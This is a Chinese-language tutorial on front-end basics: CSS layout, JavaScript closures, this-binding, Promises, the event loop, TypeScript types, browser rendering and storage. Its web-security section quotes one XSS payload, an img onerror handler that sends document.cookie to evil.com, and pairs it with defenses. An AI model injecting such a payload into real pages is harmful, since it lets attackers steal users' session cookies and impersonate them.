---
title: HTML/CSS/JS、TypeScript 与浏览器原理
updated: '2026-12-29'
description: 面向全栈与 GIS 开发的前端基础核心：CSS 布局、JS 闭包/this/原型/Promise、TypeScript 类型体操够用版、浏览器渲染与事件循环。
---

# HTML/CSS/JS、TypeScript 与浏览器原理

前端基础问题在 JS 部分最容易出「代码输出什么」的陷阱题，在 CSS 部分考布局方案。本篇把高频点一次性梳理清楚。

## HTML / CSS 核心布局

- **盒子模型**：标准盒模型（`box-sizing: content-box`）下 `width` 只包含内容宽度，实际占位宽度 = `width + padding + border`；而 `box-sizing: border-box` 下 `width` 已经包含了 `padding` 和 `border`（**项目全局设置 `* { box-sizing: border-box }` 是现代前端标配**，因为写 `width: 100%; padding: 16px` 不会在标准盒模型下超出父容器导致横向滚动条）。
- **三栏/两栏经典布局**：左侧固定宽 200px 右侧自适应，Flex 写法最简：父容器 `display: flex`，左侧 `flex: 0 0 200px`，右侧 `flex: 1; min-width: 0`（注意 **flex 子项默认 `min-width: auto`，内容太宽时不会收缩反而撑破 flex 容器，加上 `min-width: 0` 是解决 flex 子元素省略号不生效/撑爆布局的关键**！）。
- **水平垂直居中方案**：
  - Flex（最常用）：父容器 `display: flex; justify-content: center; align-items: center;`（justify 主轴居中，align 交叉轴居中；默认主轴水平）。
  - Grid：`display: grid; place-items: center;`。
  - 绝对定位 + transform（适合脱离文档流的浮层/弹窗）：子元素 `position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%);`。
- **BFC（Block Formatting Context，块级格式化上下文）**：一个独立的渲染区域，内部布局不受外部影响，内部也不影响外部。触发条件：`overflow` 不为 visible（如 `overflow: hidden`）、`display: inline-block / flex / grid`、`position: absolute/fixed`、浮动元素等。经典应用：① 清除浮动导致的高度塌陷（父容器开 BFC，浮动子元素会计入父容器高度）；② 阻止文字环绕图片（给右侧文字容器开 BFC 自动让开浮动图片）。
- **回流（Reflow / Layout）与重绘（Repaint）**：改变元素**几何尺寸、位置、盒模型属性**（width/height/margin/font-size/display 等）会触发回流（重新计算布局），回流必然引起重绘；只改**颜色、背景色、透明度**等不影响几何的属性只触发重绘不触发回流（重绘比回流便宜得多）。`transform` 和 `opacity` 变化通常能由 **GPU 合成层直接处理**不走主线程回流重绘（CSS 动画优先用 `transform: translate()` 和 `opacity` 而不是改 `top/left`）。

## JavaScript 语言核心

### 闭包（Closure）与作用域链

闭包定义：函数内嵌套函数引用了外层函数的局部变量，当内层函数被拿到外层作用域之外执行（或作为回调留存）时，由于它仍保持着对外层变量环境（Lexical Environment）的引用，**外层函数的局部变量不会被垃圾回收，依然存活并被访问**。

应用价值：实现**数据私有化**（模块封装）与**柯里化函数 / 防抖节流**。
```javascript
function createCounter() {
  let count = 0 // 外部无法直接修改 count，只能通过返回的方法操作，保证状态封装
  return {
    inc() { return ++count },
    get() { return count }
  }
}
const c = createCounter()
c.inc() // 1
```
经典陷阱：循环 `var` 声明事件监听器，3 个定时器最后都打印 `3`（因为 `var` 没有块级作用域，共享同一个变量 `i`，循环结束后 `i=3`）；改用 **`let`**（每次循环创建一个新的词法作用域绑定）即可各自打印 0、1、2。

### `this` 指向规则（优先级从高到低判断）

1. **箭头函数**：**本身没有自己的 `this`**！它的 `this` 在定义时从外层作用域词法捕获，之后 `call/apply/bind` 也无法改变它的 `this`（面试陷阱：用箭头函数当构造函数或 `obj.method = () => ...` 里的 `this` 指的是外层而非 `obj`）。
2. **`new` 绑定**：通过 `new Fn()` 调用时，`this` 指向新创建的那个实例对象。
3. **显式绑定**：`fn.call(thisArg, ...)` / `fn.apply(thisArg, [...])` / `fn.bind(thisArg)`（bind 返回一个硬绑定的新函数）。如果显式绑定的是 `null` 或 `undefined`，在非严格模式下回退到全局对象，严格模式下就是 `null`/`undefined`。
4. **隐式绑定**：对象方法调用 `obj.fn()`，`this` 指向点前面的那个对象 `obj`（注意：把 `const f = obj.fn; f()` 拆出来调用就失去了 `obj` 上下文，回退为普通调用）。
5. **默认绑定**：独立函数调用 `fn()`，非严格模式下 `this` 是 `window`（全局对象），ES Module / `'use strict'` 严格模式下 `this` 是 `undefined`。

`call`、`apply`、`bind` 三者区别：`call` 与 `apply` **立即执行**，参数分别是「一个个传参」和「数组传参」；`bind` **不立即执行**，返回一个绑定了固定 `this` 和部分预置参数的新函数。

### 原型与原型链

JS 通过原型实现继承：每个对象都有一个隐式链接 `[[Prototype]]`（代码里通过 `Object.getPrototypeOf(obj)` 或 `obj.__proto__` 访问）指向其构造函数的 `prototype` 对象。
访问 `obj.foo` 时：先查对象自身属性（自有属性优先）→ 找不到沿原型链向上找父对象的 `prototype` 属性 → 一直找到 `Object.prototype`（它的 `[[Prototype]]` 为 `null`）到头还没找到就返回 `undefined`。沿链查找属性的链条就是**原型链**。
`instanceof` 的原理：检查构造函数的 `prototype` 是否出现在目标对象的原型链上（`A.prototype` 是否在 `B.__proto__` 链条中，只能查原型链关系不能区分用不同 realm/iframe 创建的同类型对象）。

### Promise 与 async / await

Promise 三种状态：`pending`（待定，初始态）→ `fulfilled`（已成功，不可逆）/ `rejected`（已拒绝，不可逆）。
核心行为：
- `then` / `catch` / `finally` 的回调**永远是微任务（Microtask）异步执行**（即使 Promise 已经 resolve，回调也放进微任务队列等当前同步代码执行完再跑）。
- `then` 中**返回普通值**会自动包装成新的已 fulfilled Promise 传给链上下一个 `then`；**返回一个新的 Promise** 则下一个 `then` 会等待这个新 Promise 完成才执行（Promise 链式扁平化的核心）。
- **`Promise.all` vs `Promise.allSettled` vs `Promise.race` vs `Promise.any`**：
  - `all`：并发等待全部成功，结果按顺序组成数组；**任何一个 reject 立即整体 reject（短路报错）**（适合几个接口必须全部成功才能渲染页面的场景，如首屏并发拉用户、权限、字典）。
  - `allSettled`：等待全部结束（不管成功失败），返回每项 `{ status: 'fulfilled', value }` 或 `{ status: 'rejected', reason }` 的结果数组，**不会因单个失败而中断**（适合拉取多个互不依赖的非核心面板数据，失败的那个单独降级处理）。
  - `race`：谁最先落定（无论成功失败）就用谁的结果（常用于给慢接口加超时兜底：`Promise.race([fetchData(), timeoutPromise])`）。

## TypeScript 常用类型（够用且面试高频）

不需要钻模板字面量类型递归的难题，但日常写 Vue3 + Cesium 和业务接口要熟练这些：
- `interface` vs `type`：`interface` 适合定义**对象/类的结构**（天然支持声明合并 Declaration Merging，比如给 Window 接口扩展自定义属性）；`type` 是类型别名，能定义联合类型（`type Status = 'loading' | 'success' | 'error'`）、元组（`type Point2D = [number, number]`）、交叉组合等。联合类型接口没法表达，接口面向对象可继承（`extends`）。
- 常用工具类型：
  - `Partial<T>`：把 T 的所有属性变成可选（更新表单接口 patch 更新时用）。
  - `Required<T>`：全部变成必填。
  - `Pick<T, 'a' | 'b'>`：从 T 中挑出指定字段组成新类型（如下拉框只需要 id 和 name，`type Option = Pick<User, 'id' | 'name'>`）。
  - `Omit<T, 'a'>`：排除指定字段（如新建 DTO 排除后端自动生成的 `id` 和 `createTime`：`type CreateUserDto = Omit<User, 'id' | 'createTime'>`）。
  - `Record<K, V>`：构造键为 K 类型、值为 V 类型的映射对象（如字典映射 `Record<string, string>`）。
- **泛型（Generics）**：封装通用函数/组件时保留类型参数关联。例：后端统一响应接口封装 `interface ApiResponse<T> { code: number; message: string; data: T }` 与请求函数 `function request<T>(url: string): Promise<ApiResponse<T>>`，调用时 `request<UserInfo>('/user/info')` 自动获得 `data` 的具体类型提示而不是 `any`。
- `unknown` vs `any`：`any` 放弃一切类型检查（可以任意调用属性方法，破坏 TS 安全）；`unknown` 是类型安全的顶级类型——**赋值给别的类型前必须做类型收窄（`typeof x === 'string'` 判断）才允许使用**。在 `try { ... } catch (err)` 中（TS 4.4+ 默认 unknown）和接口不确定返回处优先用 `unknown` 再收窄。
- `as const`：把对象或数组断言为只读字面量类型（值类型不再是宽泛的 string 而是具体的 `'EPSG:4326'` 字面量），常用于配置常量定义。

## 浏览器渲染原理与事件循环 {#event-loop}

### 浏览器从输入 URL 到页面展示全过程（前后端都爱的开放题）

1. **URL 解析与缓存检查**：解析协议（https）、域名、端口；浏览器先查本地 DNS 缓存与强缓存（命中强缓存直接读本地文件不联网）。
2. **DNS 解析**：浏览器 DNS 缓存 → 操作系统 hosts 文件/缓存 → 本地路由器/运营商 DNS 服务器 → 递归/迭代查询根域名服务器 → 顶级域（.com）→ 权威域名服务器拿到 IP（A 记录 IPv4 / AAAA 记录 IPv6；CNAME 别名记录指向另一域名再查；TTL 缓存时间）。
3. **建立连接**：TCP 三次握手（HTTPS 在此基础上再完成 TLS 握手协商对称密钥）。
4. **发送 HTTP 请求与服务端响应**：带上 Host、Cookie、User-Agent、Accept 等头，服务端处理并返回 HTML（状态码 + 响应头 + 响应体）。
5. **浏览器解析与渲染流水线（五步）**：
   - 解析 HTML 构建 **DOM 树**（遇到 `<script>` 默认**阻塞 HTML 解析**（同步 JS 立即下载执行，因为 JS 可能通过 `document.write` 修改 DOM；加 `async` 属性下载完立即执行仍可能打断解析、不保证顺序，`defer` 则是并行下载完等 HTML 解析完按顺序执行，模块 `<script type="module">` 默认 defer 行为——性能优化知道用 defer/module 避免阻塞解析））；
   - 解析 CSS 构建 **CSSOM 树**（CSS 不阻塞 DOM 树构建但**阻塞渲染树构建和 JS 执行**——如果 JS 读样式而 CSSOM 未好会等待）；
   - DOM + CSSOM 合并生成**渲染树（Render Tree，只包含可见节点，如 `display: none` 的元素不进入渲染树，而 `visibility: hidden` 占位仍在渲染树）**；
   - **布局（Layout / Reflow）**：计算每个节点的几何坐标与盒尺寸；
   - **绘制与合成（Paint & Composite）**：分图层绘制像素并由 GPU 合成上屏。

### Event Loop 事件循环与宏微任务（必考）

JS 是单线程执行语言，靠事件循环机制实现非阻塞异步。任务分为同步任务、**微任务（Microtask）** 和 **宏任务（Macrotask）**：
- 微任务队列：**`Promise.then/catch/finally`、`queueMicrotask`、Vue 3 的 `nextTick`（底层就是 Promise.then 微任务）**、`MutationObserver`。
- 宏任务队列：**`setTimeout`、`setInterval`、DOM 事件回调（浏览器分发）、`setImmediate`（Node）、AJAX/fetch 网络请求完成回调、script 整体代码执行本身（初始宏任务）**。

**规则铁律**：执行完当前宏任务（例如当前 script 代码跑完）后，**会把当前微任务队列里所有微任务一次性清空执行完（若执行中继续产生新微任务，也会在本轮一并清完）**，然后再进入下一个宏任务。在清空微任务后浏览器有机会做一次 UI 渲染（Render 步骤夹在宏任务之间，通常一帧 16.6ms 执行一次渲染）。

经典输出题（先心算再看答案）：
```javascript
console.log('1')                          // 同步 1
setTimeout(() => console.log('2'), 0)     // 宏任务：稍后 2

Promise.resolve().then(() => {
  console.log('3')                        // 微任务 1：3
  Promise.resolve().then(() => console.log('4')) // 当前微任务链里追加的微任务：4
})

async function test() {
  console.log('5') // async 函数中 await 之前的代码是同步执行！5
  await Promise.resolve()
  console.log('6') // await 后面的代码相当于放在 then 回调里 -> 微任务！6
}
test()

console.log('7')                          // 同步 7
// 同步执行完输出顺序：1 -> 5 -> 7
// 微任务清空：3 -> 6（与第3个.then并排在微任务队列） -> 4
// 宏任务执行：2
// 完整输出：1, 5, 7, 3, 6, 4, 2
```

## 浏览器存储与 Web 安全基础

- **`localStorage` vs `sessionStorage` vs `Cookie`**：
  - 容量：Cookie 约 4KB（且每次同域 HTTP 请求都自动携带在 Cookie 头里占用带宽），Web Storage 约 **5MB**。
  - 生命周期：`localStorage` 持久存在（手动删才消失，跨标签页同源共享）；`sessionStorage` 仅在当前浏览器标签页会话内有效，关标签页即清，不同标签页互不可见；Cookie 可设 `Expires` / `Max-Age` 持久化，默认会话级。
- **Cookie 安全属性**：`HttpOnly`（禁止前端 JS 通过 `document.cookie` 读取 Cookie，能有效防止 XSS 偷走 SessionId/JWT 凭证——注意存了 HttpOnly Cookie 前端 JS 虽然读不到，但浏览器请求同域时会自动带上它，因此它防的是「偷 token」，不能自动防 CSRF！）；`Secure`（只允许 HTTPS 加密连接传输该 Cookie）；`SameSite`（`Strict` 严格限制跨站不携带、`Lax` 默认值限制跨站 POST 携带但允许顶级导航 GET 链接跳转携带、`None` 允许跨站携带但必须配合 Secure）。
- **XSS（跨站脚本攻击）**：攻击者把恶意 `<script>` 或 `onerror` 代码注入到页面中（如在评论区输入 `<img src=x onerror="fetch('http://evil.com/?cookie='+document.cookie)">`）并在其他用户浏览器执行，窃取 Cookie/LocalStorage 中的 Token、冒充用户发请求。防御：**不要对用户输入内容直接用 `v-html` 渲染**（Vue 模板默认 `{{ }}` 插值自动转义 HTML 字符就是安全的）；必须富文本展示时用 `DOMPurify` 库做白名单清洗消毒；开启 CSP 内容安全策略头限制脚本来源。
- **CSRF（跨站请求伪造）**：诱导已登录用户访问恶意网站，恶意页面里放一个指向你网站（如 `http://bank.com/transfer`）的隐藏表单或图片自动提交——浏览器因是同站目标请求会**自动带上该网站的 Cookie**，导致服务器误以为用户本人发起了转账（借助的是「Cookie 自动携带」机制，攻击者读不到响应但能发起动作）。防御：后端验证自定义请求头（如 `X-CSRF-Token` 或检查 `Origin`/`Referer` 是否来自本站，跨站表单很难自定义请求头且会触发 CORS 预检拦截）、Cookie 设 `SameSite=Lax/Strict`、关键操作要求输入验证码或二次密码确认。

---

延伸进阶阅读：[TypeScript 类型体操与工程级类型安全](/frontend/ts-engineering) · [浏览器渲染进阶、安全深水区与 SSR](/frontend/browser-sec-ssr)
